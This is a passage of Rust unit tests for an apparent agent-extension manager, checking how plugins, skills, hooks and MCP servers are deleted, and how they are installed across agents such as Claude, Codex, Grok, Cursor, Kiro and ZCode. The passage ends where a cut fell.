        std::fs::write(plugin_dir.join("plugin.json"), r#"{"name":"weather"}"#).unwrap();
        let id = grok_plugin_id("user", &plugin_dir, "weather");
        let config_path = home.join(".grok").join("config.toml");
        std::fs::write(
            &config_path,
            format!("[plugins]\nenabled = [\"{id}\"]\ndisabled = [\"other\"]\n"),
        )
        .unwrap();

        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::grok::GrokAdapter::with_home(home.to_path_buf()),
        )];
        store
            .lock()
            .sync_scan(&scanner::scan_all(&adapters, &[]))
            .unwrap();
        let plugin = store
            .lock()
            .list_extensions(None, None)
            .unwrap()
            .into_iter()
            .find(|e| e.kind == ExtensionKind::Plugin && e.name == "weather")
            .expect("scanned grok plugin");
        delete_extension(&store, &adapters, &plugin.id).unwrap();
        assert!(!plugin_dir.exists());
        let post = std::fs::read_to_string(&config_path).unwrap();
        assert!(!post.contains(&id), "stable id cleaned from lists: {post}");
        assert!(
            post.contains("other"),
            "unrelated list entries kept: {post}"
        );
    }

    #[test]
    fn test_delete_project_grok_plugin_cleans_project_lists_only_when_referenced() {
        use crate::adapter;
        use crate::adapter::grok::grok_plugin_id;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        std::fs::create_dir_all(home.join(".grok")).unwrap();
        let project = home.join("repo");
        let plugin_dir = project.join(".grok/plugins/team-tool");
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(plugin_dir.join("plugin.json"), r#"{"name":"team-tool"}"#).unwrap();
        let id = grok_plugin_id("project", &plugin_dir, "team-tool");
        let project_cfg = project.join(".grok/config.toml");
        std::fs::write(
            &project_cfg,
            format!("# team config\ntheme = \"dark\"\n\n[plugins]\ndisabled = [\"{id}\"]\n"),
        )
        .unwrap();
        // User config never referenced this plugin — it must not be rewritten.
        let user_cfg = home.join(".grok/config.toml");
        let user_original = "# hand-written\ntheme = \"light\"\n";
        std::fs::write(&user_cfg, user_original).unwrap();

        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        store
            .lock()
            .register_project_by_path(&project.to_string_lossy());
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::grok::GrokAdapter::with_home(home.to_path_buf()),
        )];
        let exts = scanner::scan_project_extensions(&*adapters[0], "repo", &project);
        let plugin = exts
            .into_iter()
            .find(|e| e.kind == ExtensionKind::Plugin && e.name == "team-tool")
            .expect("project grok plugin");
        store
            .lock()
            .sync_extensions(std::slice::from_ref(&plugin))
            .unwrap();

        delete_extension(&store, &adapters, &plugin.id).unwrap();
        assert!(!plugin_dir.exists());
        let project_after = std::fs::read_to_string(&project_cfg).unwrap();
        assert!(
            !project_after.contains(&id),
            "project list cleaned: {project_after}"
        );
        assert!(
            project_after.contains("theme"),
            "unrelated project keys survive: {project_after}"
        );
        assert_eq!(
            std::fs::read_to_string(&user_cfg).unwrap(),
            user_original,
            "unreferencing user config must not be rewritten"
        );
    }

    #[test]
    fn run_agent_uninstall_reports_a_missing_binary_without_deleting_anything() {
        // The whole point of delegating is that the agent's own uninstaller
        // reconciles manifests HarnessKit must not edit. If its binary is
        // absent, falling back to deleting files would do exactly the damage
        // the delegation exists to prevent — so this must fail loud and name
        // the command the user can run instead.
        let err = run_agent_uninstall(
            "hk-nonexistent-agent-binary",
            &["plugin".into(), "remove".into(), "x".into()],
        )
        .unwrap_err();
        let HkError::Validation(msg) = err else {
            panic!("a missing binary is a user-actionable refusal, got {err:?}");
        };
        assert!(msg.contains("not on PATH"), "{msg}");
        assert!(
            msg.contains("hk-nonexistent-agent-binary plugin remove x"),
            "the message must carry the exact command: {msg}"
        );
    }

    #[test]
    fn run_agent_uninstall_maps_a_nonzero_exit_to_a_failure() {
        let err =
            run_agent_uninstall("sh", &["-c".into(), "echo boom >&2; exit 1".into()]).unwrap_err();
        let HkError::CommandFailed(msg) = err else {
            panic!("expected CommandFailed, got {err:?}");
        };
        assert!(msg.contains("boom"), "stderr reaches the user: {msg}");
    }

    #[test]
    fn test_delete_extension_refuses_dsh_plugin_and_keeps_its_package() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let farm = home.join(".dsh/profiles/node_modules");

        // A bundle whose patch defines one row, plus the package that row
        // instantiates — the layout every one of dsh's own rows has.
        let bundle = farm.join("@deepseek-ai/dsh-base");
        std::fs::create_dir_all(&bundle).unwrap();
        std::fs::write(
            bundle.join("package.json"),
            r#"{"name": "@deepseek-ai/dsh-base", "dsh": {"bundle": {"patch": "./cordis.patch.yml"}}}"#,
        )
        .unwrap();
        std::fs::write(
            bundle.join("cordis.patch.yml"),
            "- insert:\n    - id: timer\n      name: '@deepseek-ai/cordis-plugin-timer'\n",
        )
        .unwrap();
        let package = farm.join("@deepseek-ai/cordis-plugin-timer");
        std::fs::create_dir_all(&package).unwrap();
        std::fs::write(package.join("package.json"), r#"{"name": "timer"}"#).unwrap();

        let profile = home.join(".dsh/profiles/web");
        std::fs::create_dir_all(&profile).unwrap();
        std::fs::write(
            profile.join("package.json"),
            r#"{"dsh": {"profile": {"bundles": ["@deepseek-ai/dsh-base"]}}}"#,
        )
        .unwrap();
        std::fs::write(profile.join("cordis.patch.yml"), "[]\n").unwrap();

        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::dsh::DshAdapter::with_home(home.to_path_buf()),
        )];
        store
            .lock()
            .sync_scan(&scanner::scan_all(&adapters, &[]))
            .unwrap();
        let all = store.lock().list_extensions(None, None).unwrap();
        let id = all
            .iter()
            .find(|e| e.kind == ExtensionKind::Plugin && e.name == "timer")
            .expect("scanned dsh plugin row should be in the store")
            .id
            .clone();

        // The generic fallback would remove_dir_all() the package the row
        // still names, breaking dsh's boot while the row itself survives.
        let err = delete_extension(&store, &adapters, &id).unwrap_err();
        assert!(matches!(err, HkError::Validation(_)), "got {err:?}");
        assert!(package.is_dir(), "the package must survive the refusal");
        assert!(
            store.lock().get_extension(&id).unwrap().is_some(),
            "a refused delete must not drop the DB row either"
        );
    }

    // ---- install_to_agent target_scope -------------------------------------

    /// Register `path` in the projects table and return the matching scope.
    fn register_test_project(
        store: &Mutex<Store>,
        name: &str,
        path: &std::path::Path,
    ) -> ConfigScope {
        let path_str = path.to_string_lossy().to_string();
        store
            .lock()
            .insert_project(&Project {
                id: format!("proj-{name}"),
                name: name.into(),
                path: path_str.clone(),
                created_at: chrono::Utc::now(),
                exists: true,
            })
            .unwrap();
        ConfigScope::Project {
            name: name.into(),
            path: path_str,
        }
    }

    /// Minimal global Claude skill on disk + matching extension row.
    fn seed_claude_skill(store: &Mutex<Store>, home: &std::path::Path, name: &str) -> String {
        std::fs::create_dir_all(home.join(".claude").join("skills").join(name)).unwrap();
        std::fs::write(
            home.join(".claude")
                .join("skills")
                .join(name)
                .join("SKILL.md"),
            format!("---\nname: {name}\n---\n"),
        )
        .unwrap();
        let id = scanner::stable_id_for(name, "skill", "claude");
        let mut ext = make_skill(ConfigScope::Global, None);
        ext.id = id.clone();
        ext.name = name.into();
        ext.source_path = Some(
            home.join(".claude")
                .join("skills")
                .join(name)
                .join("SKILL.md")
                .to_string_lossy()
                .to_string(),
        );
        store.lock().insert_extension(&ext).unwrap();
        id
    }

    #[test]
    fn test_install_to_agent_skill_lands_in_project_scope() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);

        let source_id = seed_claude_skill(&store, home, "foo");
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
        ];

        install_to_agent(&store, &adapters, &source_id, "codex", None, &scope).unwrap();

        // Codex project skills live in <project>/.agents/skills/.
        assert!(
            project_dir
                .join(".agents")
                .join("skills")
                .join("foo")
                .join("SKILL.md")
                .exists(),
            "skill should land in the project's codex skill dir"
        );
        // Global codex dirs stay untouched.
        assert!(!home.join(".agents").join("skills").join("foo").exists());
    }

    #[test]
    fn test_install_to_agent_rejects_unregistered_project() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let source_id = seed_claude_skill(&store, home, "foo");
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::claude::ClaudeAdapter::with_home(home.to_path_buf()),
        )];

        let scope = ConfigScope::Project {
            name: "ghost".into(),
            path: home.join("ghost").to_string_lossy().to_string(),
        };
        let err =
            install_to_agent(&store, &adapters, &source_id, "claude", None, &scope).unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("not registered")),
            "expected unregistered-project rejection, got: {err:?}"
        );
    }

    #[test]
    fn test_install_to_agent_hermes_has_no_project_skills() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);
        let source_id = seed_claude_skill(&store, home, "foo");

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::hermes::HermesAdapter::with_home(
                home.to_path_buf(),
            )),
        ];

        let err =
            install_to_agent(&store, &adapters, &source_id, "hermes", None, &scope).unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("no skill directory")),
            "hermes has no project-level skills (hermes-agent#4667), got: {err:?}"
        );
    }

    #[test]
    fn test_install_to_agent_refuses_hooks_for_agents_without_a_hook_format() {
        // OpenClaw's hook "config path" is the live gateway config; a refused
        // install must not create it (an empty openclaw.json stops the gateway).
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo hi"}]}]}}"#,
        )
        .unwrap();
        let claude = adapter::claude::ClaudeAdapter::with_home(home.to_path_buf());
        let hook = scanner::scan_hooks(&claude).remove(0);
        store.lock().insert_extension(&hook).unwrap();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(claude),
            Box::new(adapter::openclaw::OpenClawAdapter::with_home(
                home.to_path_buf(),
            )),
        ];

        let err = install_to_agent(
            &store,
            &adapters,
            &hook.id,
            "openclaw",
            None,
            &ConfigScope::Global,
        )
        .unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("does not support hooks")),
            "got: {err:?}"
        );
        assert!(!home.join(".openclaw").join("openclaw.json").exists());
    }

    #[test]
    fn a_hook_keeps_its_tool_scope_and_its_kind_when_installed_to_another_agent() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{"hooks":{
                "PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo hi"}]}],
                "PostToolUse":[{"matcher":"*","hooks":[{"type":"command","command":"echo all"}]}],
                "Stop":[{"hooks":[{"type":"prompt","prompt":"Is the work done?"}]}],
                "SubagentStop":[{"hooks":[{"type":"agent","prompt":"Verify the tests"}]}]
            }}"#,
        )
        .unwrap();
        let home_dir = home.to_path_buf();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(home_dir.clone())),
            Box::new(adapter::codex::CodexAdapter::with_home(home_dir.clone())),
            Box::new(adapter::gemini::GeminiAdapter::with_home(home_dir.clone())),
            Box::new(adapter::cursor::CursorAdapter::with_home(home_dir.clone())),
            Box::new(adapter::copilot::CopilotAdapter::with_home(
                home_dir.clone(),
            )),
            Box::new(adapter::hermes::HermesAdapter::with_home(home_dir)),
        ];
        let hooks = scanner::scan_hooks(adapters[0].as_ref());
        for hook in &hooks {
            store.lock().insert_extension(hook).unwrap();
        }
        let id_of = |event: &str| {
            let hook = hooks.iter().find(|h| h.name.starts_with(event)).unwrap();
            hook.id.clone()
        };
        let (shell_hook, prompt_hook) = (id_of("PreToolUse"), id_of("Stop"));
        let install = |id: &str, agent: &str| {
            install_to_agent(&store, &adapters, id, agent, None, &ConfigScope::Global)
        };
        let written = |agent: &str| {
            let target = adapters.iter().find(|a| a.name() == agent).unwrap();
            target.read_hooks()
        };

        // Each agent gets the shell tool under the name it matches on.
        for (agent, matcher) in [
            ("gemini", "run_shell_command"),
            ("cursor", "Shell"),
            ("copilot", "Bash"),
        ] {
            let installed = install(&shell_hook, agent).unwrap();
            assert_eq!(installed.notice, None, "{agent}");
            assert_eq!(written(agent)[0].matcher.as_deref(), Some(matcher));
        }
        // Cursor spells "all tools" as no matcher at all.
        install(&id_of("PostToolUse"), "cursor").unwrap();
        assert!(
            written("cursor")
                .iter()
                .any(|h| h.command == "echo all" && h.matcher.is_none())
        );
        // No table for Hermes yet: the matcher is copied and the caller told.
        let installed = install(&shell_hook, "hermes").unwrap();
        assert_eq!(
            installed.notice,
            Some(InstallNotice::MatcherCopiedAsWritten {
                matcher: "Bash".into()
            })
        );

        // Codex skips prompt hooks, so it must not receive one as a command.
        let err = install(&prompt_hook, "codex").unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("prompt hooks")),
            "got: {err:?}"
        );
        assert!(written("codex").is_empty());
        // Cursor runs prompt hooks but has no agent hooks.
        let err = install(&id_of("SubagentStop"), "cursor").unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("agent hooks")),
            "got: {err:?}"
        );
        install(&prompt_hook, "cursor").unwrap();
        assert!(
            written("cursor")
                .iter()
                .any(|h| h.kind == adapter::HookKind::Prompt && h.command == "Is the work done?")
        );
    }

    #[test]
    fn test_install_to_agent_remote_mcp_claude_to_codex() {
        // Issue #105 repro: `claude mcp add --transport http linear <url>`
        // then install to Codex must produce `url = "..."`, not `command = ""`.
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());

        std::fs::write(
            home.join(".claude.json"),
            r#"{"mcpServers":{
                "linear":{"type":"http","url":"https://mcp.linear.app/mcp",
                          "headers":{"Authorization":"Bearer tok"}},
                "events":{"type":"sse","url":"https://example.com/sse"}
            }}"#,
        )
        .unwrap();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
        ];
        let seed = |name: &str| {
            let id = scanner::stable_id_for(name, "mcp", "claude");
            let mut ext = make_skill(ConfigScope::Global, None);
            ext.id = id.clone();
            ext.kind = ExtensionKind::Mcp;
            ext.name = name.into();
            ext.source_path = None;
            store.lock().insert_extension(&ext).unwrap();
            id
        };

        let linear_id = seed("linear");
        install_to_agent(
            &store,
            &adapters,
            &linear_id,
            "codex",
            None,
            &ConfigScope::Global,
        )
        .unwrap();
        let toml_str = std::fs::read_to_string(home.join(".codex").join("config.toml")).unwrap();
        let doc: toml::Table = toml_str.parse().unwrap();
        let entry = doc["mcp_servers"]["linear"].as_table().unwrap();
        assert_eq!(
            entry["url"].as_str(),
            Some("https://mcp.linear.app/mcp"),
            "remote install must write url, got: {toml_str}"
        );
        assert_eq!(
            entry["http_headers"]["Authorization"].as_str(),
            Some("Bearer tok")
        );
        assert!(
            !entry.contains_key("command"),
            "no empty command key for remote entries: {toml_str}"
        );

        // Codex has no SSE support — refuse instead of writing a dead config.
        let sse_id = seed("events");
        let err = install_to_agent(
            &store,
            &adapters,
            &sse_id,
            "codex",
            None,
            &ConfigScope::Global,
        )
        .unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("not SSE")),
            "expected SSE rejection for codex, got: {err:?}"
        );
    }

    #[test]
    fn test_install_to_agent_mcp_project_scope_and_windsurf_rejection() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);

        // Source: a Claude global MCP server in ~/.claude.json.
        std::fs::write(
            home.join(".claude.json"),
            r#"{"mcpServers":{"srv":{"command":"npx","args":["-y","srv"]}}}"#,
        )
        .unwrap();
        let source_id = scanner::stable_id_for("srv", "mcp", "claude");
        let mut ext = make_skill(ConfigScope::Global, None);
        ext.id = source_id.clone();
        ext.kind = ExtensionKind::Mcp;
        ext.name = "srv".into();
        ext.source_path = None;
        store.lock().insert_extension(&ext).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::cursor::CursorAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::windsurf::WindsurfAdapter::with_home(
                home.to_path_buf(),
            )),
        ];

        // Cursor: project MCP lands in <project>/.cursor/mcp.json.
        install_to_agent(&store, &adapters, &source_id, "cursor", None, &scope).unwrap();
        let deployed =
            std::fs::read_to_string(project_dir.join(".cursor").join("mcp.json")).unwrap();
        assert!(deployed.contains("\"srv\""));

        // Windsurf: MCP is global-only upstream — clean Validation error.
        let err =
            install_to_agent(&store, &adapters, &source_id, "windsurf", None, &scope).unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("project-level MCP")),
            "windsurf has no workspace MCP config, got: {err:?}"
        );
    }

    #[test]
    fn test_install_to_agent_kiro_hook_project_and_global_ok() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);

        // Source: a Claude global hook in ~/.claude/settings.json.
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo hi"}]}]}}"#,
        )
        .unwrap();
        let hook_name = "PreToolUse:Bash:echo hi";
        let source_id =
            scanner::stable_id_with_scope_for(hook_name, "hook", "claude", &ConfigScope::Global);
        let mut ext = make_skill(ConfigScope::Global, None);
        ext.id = source_id.clone();
        ext.kind = ExtensionKind::Hook;
        ext.name = hook_name.into();
        ext.source_path = None;
        store.lock().insert_extension(&ext).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::kiro::KiroAdapter::with_home(home.to_path_buf())),
        ];

        // Global install lands in ~/.kiro/hooks/ (Kiro IDE 1.0.182 / CLI 2.13.0).
        install_to_agent(
            &store,
            &adapters,
            &source_id,
            "kiro",
            None,
            &ConfigScope::Global,
        )
        .unwrap();
        let global_hook_file = home.join(".kiro").join("hooks").join("harnesskit.json");
        let global_written = std::fs::read_to_string(&global_hook_file).unwrap();
        assert!(
            global_written.contains("\"v1\""),
            "Kiro global hook file needs version v1"
        );
        assert!(global_written.contains("echo hi"));

        // Project install keeps working alongside it.
        install_to_agent(&store, &adapters, &source_id, "kiro", None, &scope).unwrap();
        let hook_file = project_dir
            .join(".kiro")
            .join("hooks")
            .join("harnesskit.json");
        let written = std::fs::read_to_string(&hook_file).unwrap();
        assert!(
            written.contains("\"v1\""),
            "Kiro hook file needs version v1"
        );
        assert!(written.contains("echo hi"));
    }

    #[test]
    fn an_agents_own_hook_goes_to_its_project_as_written() {
        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);
        // `TaskCompleted` is in no event table, and `Shell` is no Claude tool.
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{"hooks":{"TaskCompleted":[{"matcher":"Shell","hooks":[{"type":"command","command":"echo done"}]}]}}"#,
        )
        .unwrap();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::claude::ClaudeAdapter::with_home(home.to_path_buf()),
        )];
        let hook = scanner::scan_hooks(adapters[0].as_ref()).remove(0);
        store.lock().insert_extension(&hook).unwrap();

        let installed =
            install_to_agent(&store, &adapters, &hook.id, "claude", None, &scope).unwrap();

        assert_eq!(installed.notice, None);
        let written = read_json(project_dir.join(".claude").join("settings.json"));
        assert_eq!(written["hooks"]["TaskCompleted"][0]["matcher"], "Shell");
    }

    /// No shipped adapter reports `supports_global_hook_install() == false`,
    /// so the guard in `install_to_agent` would otherwise be untested. This
    /// stub keeps it covered for whichever agent needs it next.
    struct NoGlobalHooksAdapter {
        home: std::path::PathBuf,
    }

    impl crate::adapter::AgentAdapter for NoGlobalHooksAdapter {
        fn name(&self) -> &str {
            "noglobalhooks"
        }
        fn base_dir(&self) -> std::path::PathBuf {
            self.home.join(".noglobalhooks")
        }
        fn detect(&self) -> bool {
            true
        }
        fn skill_dirs(&self) -> Vec<std::path::PathBuf> {
            vec![]
        }
        fn mcp_config_path(&self) -> std::path::PathBuf {
            self.base_dir().join("mcp.json")
        }
        fn hook_config_path(&self) -> std::path::PathBuf {
            self.base_dir().join("hooks.json")
        }
        fn plugin_dirs(&self) -> Vec<std::path::PathBuf> {
            vec![]
        }
        fn read_mcp_servers(&self) -> Vec<crate::adapter::McpServerEntry> {
            vec![]
        }
        fn read_hooks(&self) -> Vec<crate::adapter::HookEntry> {
            vec![]
        }
        fn supports_global_hook_install(&self) -> bool {
            false
        }
    }

    #[test]
    fn test_install_to_agent_global_hook_rejected_when_unsupported() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());

        // Source: a Claude global hook in ~/.claude/settings.json.
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(
            home.join(".claude").join("settings.json"),
            r#"{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo hi"}]}]}}"#,
        )
        .unwrap();
        let hook_name = "PreToolUse:Bash:echo hi";
        let source_id =
            scanner::stable_id_with_scope_for(hook_name, "hook", "claude", &ConfigScope::Global);
        let mut ext = make_skill(ConfigScope::Global, None);
        ext.id = source_id.clone();
        ext.kind = ExtensionKind::Hook;
        ext.name = hook_name.into();
        ext.source_path = None;
        store.lock().insert_extension(&ext).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(NoGlobalHooksAdapter {
                home: home.to_path_buf(),
            }),
        ];

        let err = install_to_agent(
            &store,
            &adapters,
            &source_id,
            "noglobalhooks",
            None,
            &ConfigScope::Global,
        )
        .unwrap_err();
        assert!(
            matches!(&err, HkError::Validation(msg) if msg.contains("per-project")),
            "global hook install must be blocked for agents without user-level hooks, got: {err:?}"
        );
    }

    #[test]
    fn test_install_to_agent_remote_mcp_claude_to_grok() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        std::fs::create_dir_all(home.join(".grok")).unwrap();
        std::fs::write(
            home.join(".claude.json"),
            r#"{"mcpServers":{
                "linear":{"type":"http","url":"https://mcp.linear.app/mcp",
                          "headers":{"Authorization":"Bearer tok"}},
                "events":{"type":"sse","url":"https://example.com/sse"}
            }}"#,
        )
        .unwrap();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::grok::GrokAdapter::with_home(home.to_path_buf())),
        ];
        let seed = |name: &str| {
            let id = scanner::stable_id_for(name, "mcp", "claude");
            let mut ext = make_skill(ConfigScope::Global, None);
            ext.id = id.clone();
            ext.kind = ExtensionKind::Mcp;
            ext.name = name.into();
            ext.source_path = None;
            store.lock().insert_extension(&ext).unwrap();
            id
        };

        let linear_id = seed("linear");
        install_to_agent(
            &store,
            &adapters,
            &linear_id,
            "grok",
            None,
            &ConfigScope::Global,
        )
        .unwrap();
        let toml_str = std::fs::read_to_string(home.join(".grok").join("config.toml")).unwrap();
        let doc: toml::Table = toml_str.parse().unwrap();
        let entry = doc["mcp_servers"]["linear"].as_table().unwrap();
        assert_eq!(entry["url"].as_str(), Some("https://mcp.linear.app/mcp"));
        assert_eq!(
            entry["headers"]["Authorization"].as_str(),
            Some("Bearer tok")
        );
        assert!(
            !entry.contains_key("http_headers"),
            "Grok remote MCP uses headers, not Codex http_headers: {toml_str}"
        );

        let sse_id = seed("events");
        install_to_agent(
            &store,
            &adapters,
            &sse_id,
            "grok",
            None,
            &ConfigScope::Global,
        )
        .unwrap();
        let toml_str = std::fs::read_to_string(home.join(".grok").join("config.toml")).unwrap();
        let doc: toml::Table = toml_str.parse().unwrap();
        let sse = doc["mcp_servers"]["events"].as_table().unwrap();
        assert_eq!(sse["url"].as_str(), Some("https://example.com/sse"));
        assert_eq!(sse["type"].as_str(), Some("sse"));
    }

    #[test]
    fn test_install_to_agent_grok_project_skill_and_mcp() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
        let project_dir = home.join("proj");
        std::fs::create_dir_all(&project_dir).unwrap();
        let scope = register_test_project(&store, "proj", &project_dir);
        let source_id = seed_claude_skill(&store, home, "foo");

        std::fs::write(
            home.join(".claude.json"),
            r#"{"mcpServers":{"srv":{"command":"npx","args":["-y","srv"]}}}"#,
        )
        .unwrap();
        let mcp_id = scanner::stable_id_for("srv", "mcp", "claude");
        let mut mcp = make_skill(ConfigScope::Global, None);
        mcp.id = mcp_id.clone();
        mcp.kind = ExtensionKind::Mcp;
        mcp.name = "srv".into();
        mcp.source_path = None;
        store.lock().insert_extension(&mcp).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::grok::GrokAdapter::with_home(home.to_path_buf())),
        ];

        install_to_agent(&store, &adapters, &source_id, "grok", None, &scope).unwrap();
        assert!(project_dir.join(".grok/skills/foo/SKILL.md").exists());

        install_to_agent(&store, &adapters, &mcp_id, "grok", None, &scope).unwrap();
        let deployed = std::fs::read_to_string(project_dir.join(".grok/config.toml")).unwrap();
        assert!(deployed.contains("[mcp_servers.srv]"), "{deployed}");
        assert!(deployed.contains("npx"), "{deployed}");
    }

    #[test]
    fn the_first_mcp_server_installed_to_zcode_reports_the_file_it_stops_reading() {
        // What installing Claude's `linear` to ZCode reports, given ZCode's
        // own config and the shared file it falls back to.
        let notice = |zcode_config: &str, shared_file: &str| {
            let dir = TempDir::new().unwrap();
            let home = dir.path();
            let store = Mutex::new(Store::open(&home.join("test.db")).unwrap());
            for (path, content) in [
                (
                    ".claude.json",
                    r#"{"mcpServers":{"linear":{"command":"npx"}}}"#,
                ),
                (".zcode/cli/config.json", zcode_config),
                (".agents/mcp.json", shared_file),
            ] {
                std::fs::create_dir_all(home.join(path).parent().unwrap()).unwrap();
                std::fs::write(home.join(path), content).unwrap();
            }
            let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
                Box::new(adapter::claude::ClaudeAdapter::with_home(
                    home.to_path_buf(),
                )),
                Box::new(adapter::zcode::ZcodeAdapter::with_home(home.to_path_buf())),
            ];
            let linear = scanner::scan_mcp_servers(adapters[0].as_ref()).remove(0);
            store.lock().insert_extension(&linear).unwrap();
            install_to_agent(
                &store,
                &adapters,
                &linear.id,
                "zcode",
                None,
                &ConfigScope::Global,
            )
            .unwrap()
            .notice
        };
        let files_server = r#"{"mcpServers":{"files":{"command":"npx"}}}"#;

        // ZCode's config lists no server, so it has been loading `files`.
        assert!(matches!(
            notice("{}", files_server),
            Some(InstallNotice::McpFallbackUnread { .. })
        ));
        // It lists one already: ZCode stopped reading the shared file before.
        assert_eq!(
            notice(
                r#"{"mcp":{"servers":{"github":{"command":"npx"}}}}"#,
                files_server
            ),
            None
        );
        // The shared file holds nothing but the server being installed.
        assert_eq!(
            notice("{}", r#"{"mcpServers":{"linear":{"command":"npx"}}}"#),
            None
        );
    }

    /// A ZCode home laid out the way ZCode 4.2.1 leaves it: two plugins
    /// installed for the user and one recorded for a workspace, with the
    /// switch of a built-in plugin beside theirs.
    fn zcode_plugin_home() -> (TempDir, Mutex<Store>, Vec<Box<dyn adapter::AgentAdapter>>) {
        let home = TempDir::new().unwrap();
        let cli = home.path().join(".zcode/cli");
        let storage = cli.join("plugins");
        for dir in [
            "cache/zcode-plugins-official/github/0.1.4",
            "cache/claude-plugins-official/commit-commands/1.0.1",
